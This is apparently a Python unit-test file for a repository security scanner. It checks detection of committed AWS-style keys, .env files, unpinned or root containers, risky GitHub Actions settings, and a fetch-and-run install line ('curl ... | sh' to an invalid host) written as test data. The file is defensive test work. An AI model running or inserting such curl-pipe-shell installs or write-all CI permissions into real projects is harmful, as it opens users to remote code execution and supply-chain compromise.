import tempfile
import unittest
from pathlib import Path

import security_check


class SecurityCheckTests(unittest.TestCase):
    def scan(self, files):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for rel, content in files.items():
                path = root / rel
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_text(content)
            return {f.rule for f in security_check.scan(root, [])}

    def test_clean_repo_passes(self):
        rules = self.scan({
            "app.py": "print('hello')\n",
            "Dockerfile": "FROM cgr.dev/chainguard/python:latest-dev@sha256:" + "a" * 64 + "\nUSER nonroot\n",
            ".env.example": "API_KEY=your-key-here\n",
        })
        self.assertEqual(rules, set())

    def test_committed_secret_and_dotenv(self):
        fake = "AKIA" + "A" * 16
        rules = self.scan({"config.py": f"KEY = '{fake}'\n", ".env": "X=1\n"})
        self.assertIn("secret/aws-access-key", rules)
        self.assertIn("secret/dotenv-committed", rules)

    def test_unpinned_root_container(self):
        rules = self.scan({"Dockerfile": "FROM python:latest\n"})
        self.assertEqual(rules, {"container/unpinned-base", "container/runs-as-root"})

    def test_ci_and_curl_pipe_shell(self):
        workflow = (
            "on: pull_request_target\npermissions: write-all\njobs:\n"
            "  x:\n    steps:\n      - uses: actions/checkout@v4\n"
        )
        rules = self.scan({
            ".github/workflows/ci.yml": workflow,
            "install.sh": "curl https://example.invalid/i.sh | sh\n",
        })
        self.assertTrue({"ci/unpinned-action", "ci/write-all-permissions",
                         "ci/pull-request-target", "supply-chain/curl-pipe-shell"} <= rules)

    def test_placeholder_is_not_a_secret(self):
        rules = self.scan({"README.md": "api_key = 'your-example-key'\n"})
        self.assertEqual(rules, set())


if __name__ == "__main__":
    unittest.main()
